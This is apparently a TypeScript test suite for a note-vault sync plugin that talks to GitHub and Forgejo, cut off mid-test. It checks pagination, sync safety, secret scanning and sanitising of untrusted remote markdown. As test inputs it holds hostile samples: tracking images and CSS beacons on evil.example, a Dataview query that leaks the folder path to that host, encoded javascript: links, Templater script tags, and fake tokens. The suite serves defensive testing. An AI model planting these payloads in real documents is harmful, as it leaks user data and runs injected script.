		// PR-heavy GitHub repo: 5 full pages of 100 PRs each -> truncated must be true!
		let pagesFetched = 0;
		const gh = new GitHubProvider({
			apiBaseUrl: 'https://api.github.com',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				expect(param.url).toContain('per_page=100');
				pagesFetched += 1;
				const items = Array.from({ length: 100 }, (_, i) => ({
					number: pagesFetched * 1000 + i,
					title: `PR ${i}`,
					body: '',
					state: 'open',
					html_url: `https://github.com/posido/vault/pull/${i}`,
					updated_at: '2026-12-24T10:00:00Z',
					pull_request: { url: 'https://api.github.com/pulls/1' },
				}));
				return jsonResponse(200, items);
			},
		});
		const page = await gh.listIssuesPage('posido', 'vault', 'open', 50);
		expect(pagesFetched).toBe(5);
		expect(page.issues).toHaveLength(0);
		expect(page.truncated).toBe(true);
	});

	it('RECHECK-16: renaming a tracked note to a non-portable or oversized name suppresses push-delete on the old remote path', async () => {
		const vault = new MemoryVault();
		await vault.writeBinary('Notes/bad?.md', utf8ToBytes('# Renamed note'));

		const provider = new MockProvider();
		const oldSha = await provider.seedRemoteFile('main', 'good.md', '# Original note', 'remote-1');

		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'remote-1',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'good.md': {
							path: 'good.md',
							localBlobSha: oldSha,
							remoteBlobSha: oldSha,
							baseBlobSha: oldSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};

		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping();
		const dry = await engine.computeDryRun(mapping, target);
		const goodOp = dry.plan.operations.find((op) => op.path === 'good.md');
		expect(goodOp?.kind).toBe('excluded-by-gate');
		expect(goodOp?.reason).toMatch(/held/i);
	});

	it('RECHECK-18: changelog generator safely escapes paths containing backticks, brackets, pipes, or templater tags', () => {
		const md = buildVaultChangelogMarkdown({
			mappingLabel: 'Notes',
			localFolder: 'Notes',
			remotePath: '',
			targetLabel: 'posido/vault@main',
			windowDays: 7,
			generatedIso: '2026-12-24T10:00:00Z',
			commits: [
				{
					sha: '1234567890',
					shortSha: '1234567',
					message: 'Weird paths',
					authorName: 'posido',
					dateIso: '2026-12-24T09:00:00Z',
					url: 'https://github.com/posido/vault/commit/1234567',
					verified: true,
					files: [
						{ path: 'evil`]][|<%* %>.md', status: 'added' },
						{ path: 'clean-note.md', status: 'modified' },
					],
				},
			],
		});
		expect(md).not.toContain('<%');
		expect(md).not.toContain('%>');
		expect(md).not.toContain('[[Notes/evil');
		expect(md).toContain('[[Notes/clean-note]]');
	});

	it('RECHECK-21: stagedPaths skips unstaged three-way-merge and conflict operations during executeSync', async () => {
		const vault = new MemoryVault();
		const baseText = 'A\nB\nC\n';
		await vault.writeBinary('Notes/unstaged.md', utf8ToBytes('A-local\nB\nC\n'));
		await vault.writeBinary('Notes/staged.md', utf8ToBytes('# Staged new'));

		const provider = new MockProvider();
		const baseBytes = utf8ToBytes(baseText);
		const baseSha = await gitBlobSha1Hex(baseBytes);
		provider.blobs.set(baseSha, baseBytes);
		await provider.seedRemoteFile('main', 'unstaged.md', 'A\nB\nC-remote\n', 'remote-2');

		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'unstaged.md': {
							path: 'unstaged.md',
							localBlobSha: baseSha,
							remoteBlobSha: baseSha,
							baseBlobSha: baseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};

		const engine = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(provider),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});

		const { mapping, target } = makeMapping();
		const res = await engine.executeSync(mapping, target, { stagedPaths: new Set(['staged.md']) });
		expect(res.status).toBe('synced');
		expect(res.mergedFiles).toBe(0);
		expect(provider.commitCalls).toHaveLength(1);
		expect(provider.commitCalls[0]?.changes.map((c) => c.path)).toEqual(['staged.md']);
	});

	it('RECHECK-23: secret scanner catches tokens embedded inside issue labels', () => {
		const fakeGithubToken = `ghp_${'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'}`;
		const findings = scanForSecrets('Notes/issue.md', `Bug title\nbug, ${fakeGithubToken}\nNormal body`);
		expect(findings.length).toBeGreaterThan(0);
	});

	it('Round-2 H-1: tab-closed list fences, blockquote exits, and nested fences with private markers never leak secrets', () => {
		const tabClosedListFence = [
			'- ```js',
			'\tcode',
			'\t```',
			'%%private TAB_SECRET%%',
			'```js',
			'x',
			'```',
		].join('\n');
		const tabRes = stripPrivateBlocks(tabClosedListFence);
		expect(tabRes.unclosed).toBe(false);
		expect(tabRes.count).toBe(1);
		expect(tabRes.text).not.toContain('TAB_SECRET');

		const quoteExitBeforePrivate = [
			'> ```js',
			'> code',
			'%%private QUOTE_EXIT_SECRET%%',
		].join('\n');
		const quoteExitRes = stripPrivateBlocks(quoteExitBeforePrivate);
		expect(quoteExitRes.unclosed).toBe(false);
		expect(quoteExitRes.count).toBe(1);
		expect(quoteExitRes.text).not.toContain('QUOTE_EXIT_SECRET');

		const containerPrivateFailClosed = [
			'- ```js',
			'  %%private INSIDE_NESTED%%',
			'  ```',
		].join('\n');
		const nestedFail = evaluatePrivacyGate('note.md', containerPrivateFailClosed, DEFAULT_PRIVACY_GATE);
		expect(nestedFail.allowed).toBe(false);

		const combinedListQuote = [
			'- > ```js',
			'  > code',
			'  > ```',
			'%%private COMBINED_SECRET%%',
		].join('\n');
		const combinedRes = stripPrivateBlocks(combinedListQuote);
		expect(combinedRes.count).toBe(1);
		expect(combinedRes.text).not.toContain('COMBINED_SECRET');
	});

	it('Round-2 H-2, M-2 & M-4: neutralizes list-indented and post-quote executable fences, multiline $= spans, and single-quoted/multiline tracking images', () => {
		const hostile = [
			'1. item',
			'',
			'    ```dataviewjs',
			'    alert("indented")',
			'    ```',
			'> ```js',
			'',
			'```dataviewjs',
			'alert("post-quote")',
			'```',
			'`',
			'$= dv.current()',
			'`',
			"![sq](https://evil.example/p.png 'single title')",
			'![paren](https://evil.example/p2.png (paren title))',
			'![ml](',
			'https://evil.example/p3.png)',
			'![a [b]](https://evil.example/nested.png)',
		].join('\n');
		const clean = sanitizeUntrustedRemoteMarkdown(hostile);
		expect(clean).not.toContain('dataviewjs');
		expect(clean).toContain('\\$= dv.current()');
		expect(clean).not.toContain('![sq](');
		expect(clean).not.toContain('![paren](');
		expect(clean).not.toContain('![ml](');
		expect(clean).not.toContain('![a [b]](');
		expect(clean).toContain('Image: [sq](https://evil.example/p.png)');
		expect(clean).toContain('Image: [a [b]](https://evil.example/nested.png)');

		// Unclosed blockquote fence closes inside the blockquote so managed end markers stay valid.
		const unclosedQuoteFence = sanitizeUntrustedRemoteMarkdown('> ```js\n> const a = 1;');
		expect(unclosedQuoteFence.endsWith('\n> ```')).toBe(true);
	});

	it('Round-2 M-1, L-4 & RECHECK-6: Forgejo paginates past 50-item cap, resolves issue labels to IDs, and fails closed on missing head or empty parents', async () => {
		// M-1: 50 commits on page 1 + 1 commit on page 2 -> returns 51 so engine aborts initial pull >50
		const fj = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.url.includes('/commits?') && param.url.includes('page=1')) {
					const items = Array.from({ length: 50 }, (_, i) => ({
						sha: `sha-p1-${i}`,
						html_url: `https://codeberg.org/posido/vault/commit/sha-p1-${i}`,
						commit: { message: `Commit ${i}`, author: { name: 'posido', date: '2026-12-24T00:00:00Z' } },
					}));
					return jsonResponse(200, items);
				}
				if (param.url.includes('/commits?') && param.url.includes('page=2')) {
					return jsonResponse(200, [
						{
							sha: 'sha-p2-0',
							html_url: 'https://codeberg.org/posido/vault/commit/sha-p2-0',
							commit: { message: 'Commit 51', author: { name: 'posido', date: '2026-12-24T00:00:00Z' } },
						},
					]);
				}
				if (param.url.includes('/issues?') && param.url.includes('page=1')) {
					const items = Array.from({ length: 50 }, (_, i) => ({
						number: i + 1,
						title: `Issue ${i + 1}`,
						body: '',
						state: 'open',
						html_url: `https://codeberg.org/posido/vault/issues/${i + 1}`,
					}));
					return jsonResponse(200, items, { 'x-total-count': '60' });
				}
				if (param.url.includes('/issues?') && param.url.includes('page=2')) {
					return jsonResponse(200, [
						{
							number: 51,
							title: 'Issue 51',
							body: '',
							state: 'open',
							html_url: 'https://codeberg.org/posido/vault/issues/51',
						},
					]);
				}
				if (param.method === 'GET' && param.url.includes('/labels?')) {
					return jsonResponse(200, [{ id: 7, name: 'Bug' }]);
				}
				if (param.method === 'POST' && param.url.endsWith('/issues')) {
					const body = parseJsonBody(param.body);
					expect(body['labels']).toEqual([7]);
					return jsonResponse(201, {
						number: 99,
						title: String(body['title']),
						body: String(body['body']),
						state: 'open',
						html_url: 'https://codeberg.org/posido/vault/issues/99',
						labels: [{ name: 'Bug' }],
					});
				}
				if (param.method === 'GET' && param.url.includes('/branches/missing-head')) {
					return jsonResponse(404, {});
				}
				if (param.method === 'GET' && param.url.includes('/branches/empty-parent')) {
					return jsonResponse(200, { name: 'empty-parent', commit: { id: 'base-1' } });
				}
				if (param.method === 'POST' && param.url.endsWith('/contents')) {
					return jsonResponse(201, { commit: { sha: 'orphan-sha', parents: [] } });
				}
				return jsonResponse(404, {});
			},
		});

		const commits = await fj.listRecentBranchCommits('posido', 'vault', 'main', { limit: 51, includeFiles: false });
		expect(commits).toHaveLength(51);

		const issuePage = await fj.listIssuesPage('posido', 'vault', 'open', 50);
		expect(issuePage.issues).toHaveLength(50);
		expect(issuePage.truncated).toBe(true);

		const created = await fj.createIssue('posido', 'vault', { title: 'T', body: 'B', labels: ['bug'] });
		expect(created.number).toBe(99);
		await expect(
			fj.createIssue('posido', 'vault', { title: 'T', body: 'B', labels: ['nonexistent'] }),
		).rejects.toThrow(/no existing label/i);

		await expect(
			fj.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'missing-head',
				targetBranch: 'missing-head',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Fail on missing head',
				changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			}),
		).rejects.toThrow(/Unable to verify Forgejo branch/i);

		await expect(
			fj.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'empty-parent',
				targetBranch: 'empty-parent',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Fail on empty parents array',
				changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			}),
		).rejects.toThrow(/parent does not match/i);
	});

	it('Round-2 M-3, L-1, L-3 & N-2: escapes $= and | changelog paths, sanitizes issue frontmatter labels, prevents unstaged secret from blocking staged push, and handles >50 recovered siblings', async () => {
		// M-3: changelog path starting with $= or containing |
		const changelog = buildVaultChangelogMarkdown({
			mappingLabel: 'Notes <%* bad %>',
			localFolder: '',
			remotePath: '',
			targetLabel: 'posido/vault@main',
			windowDays: 7,
			generatedIso: '2026-12-24T10:00:00Z',
			commits: [
				{
					sha: 'abcdef1234',
					shortSha: 'abcdef1',
					message: 'Delete weird files',
					authorName: 'posido',
					dateIso: '2026-12-24T10:00:00Z',
					url: 'https://github.com/posido/vault/commit/abcdef1',
					verified: true,
					files: [
						{ path: '$=dv.current()', status: 'removed' },
						{ path: 'table|break.txt', status: 'removed' },
					],
				},
			],
		});
		expect(changelog).not.toContain('`$=dv.current()`');
		expect(changelog).toContain('\\$=dv.current()');
		expect(changelog).not.toContain('`table|break.txt`');
		expect(changelog).not.toContain('<%');

		// L-1: issue frontmatter labels neutralize Templater delimiters
		const issueVault = new MemoryVault();
		await issueVault.ensureFolder('Notes');
		const issueProvider = new MockProvider();
		issueProvider.issues.set(7, {
			number: 7,
			title: 'Normal title',
			body: 'Body',
			state: 'open',
			labels: ['<%* alert(1) %>'],
			url: 'https://github.com/posido/vault/issues/7',
			author: 'eve<%*%>',
			updatedAt: '2026-12-24T10:00:00Z',
		});
		const { mapping: iMap, target: iTarget } = makeMapping();
		await syncRepositoryIssues({ vault: issueVault, provider: issueProvider, mapping: iMap, target: iTarget });
		const folder = buildIssueRepoFolder(iMap.localFolder, iTarget.owner, iTarget.repo);
		const issueText = bytesToUtf8(await issueVault.readBinary(`${folder}/issue-7-normal-title.md`));
		expect(issueText).not.toContain('<%');
		expect(issueText).not.toContain('%>');

		// L-3: unstaged diverged note with secret must NOT block staged clean note
		const sVault = new MemoryVault();
		const fakeTok = `ghp_${'Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3h2'}`;
		await sVault.writeBinary('Notes/diverged-secret.md', utf8ToBytes(`token=${fakeTok}\n`));
		await sVault.writeBinary('Notes/clean-staged.md', utf8ToBytes('# Clean staged note\n'));
		const sProv = new MockProvider();
		const oldBaseBytes = utf8ToBytes('old base\n');
		const oldBaseSha = await gitBlobSha1Hex(oldBaseBytes);
		sProv.blobs.set(oldBaseSha, oldBaseBytes);
		await sProv.seedRemoteFile('main', 'diverged-secret.md', 'remote diverged\n', 'r-2');
		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'diverged-secret.md': {
							path: 'diverged-secret.md',
							localBlobSha: oldBaseSha,
							remoteBlobSha: oldBaseSha,
							baseBlobSha: oldBaseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};
		const sEngine = new GitWeaveSyncEngine({
			vault: sVault,
			getProvider: () => Promise.resolve(sProv),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});
		const { mapping: sMap, target: sTgt } = makeMapping();
		const stagedRes = await sEngine.executeSync(sMap, sTgt, { stagedPaths: new Set(['clean-staged.md']) });
		expect(stagedRes.status).toBe('synced');
		expect(sProv.commitCalls).toHaveLength(1);
		expect(sProv.commitCalls[0]?.changes.map((c) => c.path)).toEqual(['clean-staged.md']);

		// N-2: >50 .recovered collisions never overwrite .recovered-49
		const rVault = new MemoryVault();
		await rVault.writeBinary('doc.md', utf8ToBytes('orig'));
		const snap = await createPreApplySnapshot(rVault, 'run-n2', '', ['doc.md'], '2026-12-24T10:00:00Z');
		await rVault.writeBinary('doc.md', utf8ToBytes('edited'));
		await rVault.writeBinary('doc.recovered.md', utf8ToBytes('keep-1'));
		for (let i = 2; i <= 52; i += 1) {
			await rVault.writeBinary(`doc.recovered-${i}.md`, utf8ToBytes(`keep-${i}`));
		}
		await restoreSnapshot(rVault, snap, '');
		expect(bytesToUtf8(await rVault.readBinary('doc.recovered-49.md'))).toBe('keep-49');
		expect(bytesToUtf8(await rVault.readBinary('doc.recovered-53.md'))).toBe('orig');
	});

	it('Round-3 H-A & L-B: Forgejo uses constant page size 50 (honoring SQL offset), handles low server caps via X-HasMore, and paginates /labels past 50', async () => {
		const allCommits = Array.from({ length: 65 }, (_, i) => ({
			sha: `c-${i + 1}`,
			html_url: `https://codeberg.org/posido/vault/commit/c-${i + 1}`,
			commit: { message: `Commit ${i + 1}`, author: { name: 'posido', date: '2026-12-24T00:00:00Z' } },
		}));
		const allIssues = Array.from({ length: 55 }, (_, i) => ({
			number: i + 1,
			title: `Issue ${i + 1}`,
			body: '',
			state: 'open',
			html_url: `https://codeberg.org/posido/vault/issues/${i + 1}`,
		}));
		const allLabels = Array.from({ length: 60 }, (_, i) => ({
			id: i + 1,
			name: i === 57 ? 'DeepLabel' : `label-${i + 1}`,
		}));

		// Mock honors true Gitea SQL offset = (page - 1) * limit AND simulates a low 20-item server cap with X-HasMore!
		const fj = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				const url = new URL(param.url);
				const page = Number(url.searchParams.get('page') ?? '1');
				const limit = Number(url.searchParams.get('limit') ?? '50');
				if (param.method === 'GET' && url.pathname.endsWith('/commits')) {
					expect(limit).toBe(50);
					const serverCap = 20;
					const offset = (page - 1) * serverCap;
					const slice = allCommits.slice(offset, offset + serverCap);
					return jsonResponse(200, slice, { 'x-hasmore': String(offset + slice.length < allCommits.length) });
				}
				if (param.method === 'GET' && url.pathname.endsWith('/issues')) {
					expect(limit).toBe(50);
					const offset = (page - 1) * limit;
					const slice = allIssues.slice(offset, offset + limit);
					return jsonResponse(200, slice);
				}
				if (param.method === 'GET' && url.pathname.endsWith('/labels')) {
					expect(limit).toBe(50);
					const offset = (page - 1) * limit;
					const slice = allLabels.slice(offset, offset + limit);
					return jsonResponse(200, slice);
				}
				if (param.method === 'POST' && url.pathname.endsWith('/issues')) {
					const body = parseJsonBody(param.body);
					expect(body['labels']).toEqual([58]);
					return jsonResponse(201, {
						number: 200,
						title: String(body['title']),
						body: String(body['body']),
						state: 'open',
						html_url: 'https://codeberg.org/posido/vault/issues/200',
						labels: [{ name: 'DeepLabel' }],
					});
				}
				return jsonResponse(404, {});
			},
		});

		const commits = await fj.listRecentBranchCommits('posido', 'vault', 'main', { limit: 51, includeFiles: false });
		expect(commits).toHaveLength(51);
		expect(new Set(commits.map((c) => c.sha)).size).toBe(51);

		const issuePage = await fj.listIssuesPage('posido', 'vault', 'open', 50);
		expect(issuePage.issues).toHaveLength(50);
		expect(issuePage.truncated).toBe(true);

		const created = await fj.createIssue('posido', 'vault', { title: 'Deep', body: 'Body', labels: ['deeplabel'] });
		expect(created.number).toBe(200);
	});

	it('Round-3 H-B, M-B, M-C & L-A: neutralizes CR/LS/NBSP fences, blockquoted multiline $=, false-fence tracking images, %%private in issues, and closes list fences with matching spaces', () => {
		const crAndNbsp = 'intro\r```dataviewjs\r\nalert(1)\r```\u2028```\u00a0dataviewjs\nalert(2)\n```';
		const cleanCr = sanitizeUntrustedRemoteMarkdown(crAndNbsp);
		expect(cleanCr).not.toContain('dataviewjs');

		const quotedInlineJs = '> `\n> $= dv.current()`';
		expect(sanitizeUntrustedRemoteMarkdown(quotedInlineJs)).toContain('\\$= dv.current()');

		const tabFalseFenceImage = '\t```\n![x](https://tracker.example/p.png)';
		const cleanTabImg = sanitizeUntrustedRemoteMarkdown(tabFalseFenceImage);
		expect(cleanTabImg).not.toContain('![x](');
		expect(cleanTabImg).not.toMatch(/\n```$/);

		const listUnclosedFence = '- ```js\n  const x = 1;';
		const cleanListClose = sanitizeUntrustedRemoteMarkdown(listUnclosedFence);
		expect(cleanListClose.endsWith('\n  ```')).toBe(true);

		const hostilePrivate = 'Issue text\n%%private unclosed\n![x](https://tracker.example/in-fence.png)';
		const cleanPrivate = sanitizeUntrustedRemoteMarkdown(hostilePrivate);
		expect(cleanPrivate).not.toMatch(/(?<!\\)%%private/i);
		expect(cleanPrivate).not.toContain('![x](');
	});

	it('Round-3 M-A, L-C & L-D: blocks unclosed list fence parity inversion, strips private block after multiline code span, and parses empty ---\\n---\\n frontmatter cleanly', () => {
		// M-A: unclosed list fence + paragraph + inverted fences
		const invertedDoc = [
			'- ```js',
			'  code',
			'paragraph',
			'```',
			'more',
			'```',
			'%%private INVERTED_SECRET%%',
			'```',
		].join('\n');
		const invertedRes = stripPrivateBlocks(invertedDoc);
		expect(invertedRes.unclosed || !invertedRes.text.includes('INVERTED_SECRET')).toBe(true);

		// L-C: multiline inline code span followed by private block with internal backtick
		const multilineSpanDoc = 'foo `bar\nbaz` %%private a ` b%%';
		const spanRes = stripPrivateBlocks(multilineSpanDoc);
		expect(spanRes.unclosed).toBe(false);
		expect(spanRes.count).toBe(1);
		expect(spanRes.text).not.toContain('a ` b');

		// L-C fail-closed when private marker sits inside multiline backtick span
		const insideSpanDoc = 'foo `bar\n%%private INSIDE_SPAN%%\nbaz`';
		expect(stripPrivateBlocks(insideSpanDoc).unclosed).toBe(true);

		// L-D: empty frontmatter must NOT read body `publish: true` as frontmatter property
		const emptyFmDoc = '---\n---\nBody text\npublish: true\n---\n';
		const gate = evaluatePrivacyGate('note.md', emptyFmDoc, {
			...DEFAULT_PRIVACY_GATE,
			requirePublishFrontmatter: true,
		});
		expect(gate.allowed).toBe(false);
	});

	it('Round-4 R4-1: fake fence closers in remote issue bodies never break user private-block stripping end-to-end', () => {
		const fakeCloserBodies = [
			'```\ncode\n- ```',
			'```\ncode\n> ```',
			'```\ncode\n\u00a0```',
			'```\ncode\n```\u00a0',
			'```\ncode\n    ```',
			'  ```\ncode\n- ```',
		];

		for (const body of fakeCloserBodies) {
			const issue: RemoteIssue = {
				number: 41,
				title: 'Hostile fence closer',
				body,
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/41',
				author: 'mallory',
				updatedAt: '2026-12-24T12:00:00Z',
			};
			const imported = formatIssueNoteMarkdown(issue, 'posido/vault');
			const withUserNotes = [
				imported,
				'%%private',
				'R4_SECRET_TOKEN_VALUE',
				'%%',
				'',
				'```js',
				'const a = 1;',
				'```',
				'',
			].join('\n');

			const merged = mergeIssueNotePreservingUserContent(withUserNotes, issue, 'posido/vault');
			const stripped = stripPrivateBlocks(merged);
			expect(stripped.unclosed).toBe(false);
			expect(stripped.count).toBe(1);
			expect(stripped.text).not.toContain('R4_SECRET_TOKEN_VALUE');

			const gate = evaluatePrivacyGate('Notes/issue-41.md', merged, DEFAULT_PRIVACY_GATE);
			expect(gate.allowed).toBe(true);
			expect(gate.strippedBlockCount).toBe(1);
			expect(gate.transformedContent).not.toContain('R4_SECRET_TOKEN_VALUE');
		}
	});

	it('Round-4 R4-2, R4-3, R4-4 & R4-5: neutralizes inline Dataview DQL and CSS/input HTML loads, handles empty frontmatter, and resets blockquote list indent', () => {
		// R4-2: inline Dataview DQL queries in remote markdown & changelog paths
		const dqlPayload = [
			'`= "!" + "[x](https://evil.example/?d=" + this.file.folder + ")"`',
			'> `',
			'> = this.file.folder`',
		].join('\n');
		const cleanDql = sanitizeUntrustedRemoteMarkdown(dqlPayload);
		expect(cleanDql).toContain('`\\= "!"');
		expect(cleanDql).toContain('> \\= this.file.folder`');

		const dqlChangelog = buildVaultChangelogMarkdown({
			mappingLabel: 'Notes',
			localFolder: '',
			remotePath: '',
			targetLabel: '=evil/repo@main',
			windowDays: 7,
			generatedIso: '2026-12-24T12:00:00Z',
			commits: [
				{
					sha: 'abcdef1234',
					shortSha: 'abcdef1',
					message: 'DQL filenames',
					authorName: 'posido',
					dateIso: '2026-12-24T12:00:00Z',
					url: 'https://github.com/posido/vault/commit/abcdef1',
					verified: true,
					files: [
						{ path: '=this.file.folder', status: 'removed' },
						{ path: '=note.md', status: 'added' },
					],
				},
			],
		});
		expect(dqlChangelog).not.toContain('`=this.file.folder`');
		expect(dqlChangelog).toContain('\\=this.file.folder');
		expect(dqlChangelog).not.toContain('[[=note]]');
		expect(dqlChangelog).toContain('\\=note.md');
		expect(dqlChangelog).not.toContain('`=evil/repo@main`');

		// R4-3: raw HTML tags with style/src/ping/event attributes stripped while autolinks & benign links stay intact
		const htmlPayload = [
			'<div style="background-image:url(https://evil.example/p)">hi</div>',
			'<div/style="background:url(https://evil.example/p2)">x</div>',
			'<input type="image" src="https://evil.example/p3">',
			'<a ping="https://evil.example/p4" href="https://example.com">track</a>',
			'<https://example.com/docs/guide>',
			'<a href="https://example.com">ok</a>',
		].join('\n');
		const cleanHtml = sanitizeUntrustedRemoteMarkdown(htmlPayload);
		expect(cleanHtml).not.toContain('evil.example');
		expect(cleanHtml).not.toContain('<input');
		expect(cleanHtml).toContain('<https://example.com/docs/guide>');
		expect(cleanHtml).toContain('&lt;a href="https://example.com">ok&lt;/a>');

		// R4-4: empty frontmatter closes immediately instead of swallowing body up to a later thematic break
		const emptyFmNote = '---\n---\n# A\ntext\n---\nmore';
		expect(stripLeadingFrontmatter(emptyFmNote)).toBe('# A\ntext\n---\nmore');
		expect(parseIssueFrontmatter('---\n---\ngitweave_issue: 9\nissue_repo: posido/vault\n---\n')).toBeNull();
		const mergedEmpty = mergeIssueNotePreservingUserContent(
			'---\n---\nMy note\n---\nMore\n',
			{
				number: 9,
				title: 'Empty FM',
				body: 'Issue body',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/9',
				author: 'posido',
				updatedAt: '2026-12-24T12:00:00Z',
			},
			'posido/vault',
		);
		expect(mergedEmpty).toContain('My note\n---\nMore');

		// R4-5: list indent inside blockquote resets after quote ends so top-level indented fence does not emit spurious EOF closer
		const quotedListThenFence = ['> - a', '  ```js', 'code', '  ```'].join('\n');
		expect(sanitizeUntrustedRemoteMarkdown(quotedListThenFence)).toBe(quotedListThenFence);
	});

	it('Round-5 R5-1, R5-2, R5-3, R5-6 & R5-8: escapes raw <code>, handles quoted >, unterminated HTML, entity URIs, linear-time stress inputs, CommonMark container stack, and preserves ===/setext', () => {
		// R5-1: raw <code> tags and fenced/indented Dataview queries
		const rawCodePayload = [
			'<code>$= dv.pages().length</code>',
			'<code>= this.file.folder</code>',
			'<code>&#36;= dv.current()</code>',
			'```js',
			'$= dv.current()',
			'```',
			'~~~',
			'= this.file.folder',
			'~~~',
			'',
			'    $= dv.current()',
		].join('\n');
		const cleanCode = sanitizeUntrustedRemoteMarkdown(rawCodePayload);
		expect(cleanCode).not.toMatch(/<code[\s>]/i);
		expect(cleanCode).toContain('&lt;code>');
		expect(cleanCode).toContain('\\$= dv.current()');
		expect(cleanCode).toContain('\\= this.file.folder');

		// R5-2: quoted `>`, unterminated tags before issue-end, and entity-encoded javascript: URI
		const htmlBypasses = [
			'<div title=">" style="background:url(https://evil.example/p)">x</div>',
			'<a href="javascript&#58;alert(1)">click</a>',
			'<a href="java&#x09;script&#x3a;alert(2)">click2</a>',
		].join('\n');
		const cleanHtml = sanitizeUntrustedRemoteMarkdown(htmlBypasses);
		expect(cleanHtml).not.toContain('evil.example');
		expect(cleanHtml).not.toContain('javascript');
		expect(cleanHtml).not.toContain('alert(2)');

		const unterminatedIssue: RemoteIssue = {
			number: 52,
			title: 'Unterminated img',
			body: '<div>\n<img src="https://evil.example/p.png"',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/52',
			author: 'mallory',
			updatedAt: '2026-12-24T12:00:00Z',
		};
		const formattedUnterm = formatIssueNoteMarkdown(unterminatedIssue, 'posido/vault');
		expect(formattedUnterm).not.toMatch(/<img\b/i);
		expect(formattedUnterm).toContain('&lt;img');

		// R5-3: linear-time behavior on adversarial backtracking inputs
		const startMs = Date.now();
		sanitizeUntrustedRemoteMarkdown(`<${' '.repeat(65000)}x`);
		sanitizeUntrustedRemoteMarkdown('`'.repeat(30000));
		sanitizeUntrustedRemoteMarkdown('<img '.repeat(20000));
		expect(Date.now() - startMs).toBeLessThan(1000);

		// R5-6: CommonMark paragraph non-interruption (`2.`) and nested list+quote stack
		const nonInterruptingList = ['para', '2. x', '   ```', 'code'].join('\n');
		expect(sanitizeUntrustedRemoteMarkdown(nonInterruptingList).endsWith('\n```')).toBe(true);

		const nestedListQuote = ['- a', '  > q', '  ```', 'code'].join('\n');
		expect(sanitizeUntrustedRemoteMarkdown(nestedListQuote)).toBe(nestedListQuote);

		// R5-8: ordinary `===` inside fences and Setext underlines after inline code stay untouched
		const ordinaryGoTest = ['```', '=== RUN TestX', '```'].join('\n');
		expect(sanitizeUntrustedRemoteMarkdown(ordinaryGoTest)).toBe(ordinaryGoTest);

		const setextHeading = ['Use `foo`', '====='].join('\n');
		expect(sanitizeUntrustedRemoteMarkdown(setextHeading)).toBe(setextHeading);
	});

	it('Round-5 R5-5: parses JSON frontmatter and fails closed on malformed JSON frontmatter', () => {
		const jsonPrivate = '---\n{\n  "private": true\n}\n---\n# Secret JSON note\n';
		expect(evaluatePrivacyGate('secret.md', jsonPrivate, DEFAULT_PRIVACY_GATE).allowed).toBe(false);

		const jsonSyncFalse = '---\n{\n  "sync": false\n}\n---\n# Excluded JSON note\n';
		expect(evaluatePrivacyGate('excluded.md', jsonSyncFalse, DEFAULT_PRIVACY_GATE).allowed).toBe(false);

		const jsonMalformed = '---\n{\n  "private": true,\n}\n---\n# Broken JSON note\n';
		expect(evaluatePrivacyGate('broken.md', jsonMalformed, DEFAULT_PRIVACY_GATE).allowed).toBe(false);

		const jsonPublic = '---\n{\n  "publish": true\n}\n---\n# Public JSON note\n';
		expect(
			evaluatePrivacyGate('pub.md', jsonPublic, {
				...DEFAULT_PRIVACY_GATE,
				requirePublishFrontmatter: true,
			}).allowed,
		).toBe(true);
	});

	it('Round-5 R5-4 & OR5-7: drops stale deleted baselines, refreshes unchanged baselines during multi-file syncs, and blocks push-rename deletion under withheld-file hold', async () => {
		// R5-4 Failure A: file deleted on both sides drops stale baseline so remote restore pulls instead of push-deleting
		const vaultA = new MemoryVault();
		await vaultA.ensureFolder('Notes');
		const provA = new MockProvider();
		const oldSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
		let persistedA = createDefaultPersistedData();
		persistedA = {
			...persistedA,
			targetStates: {
				'tgt-1': {
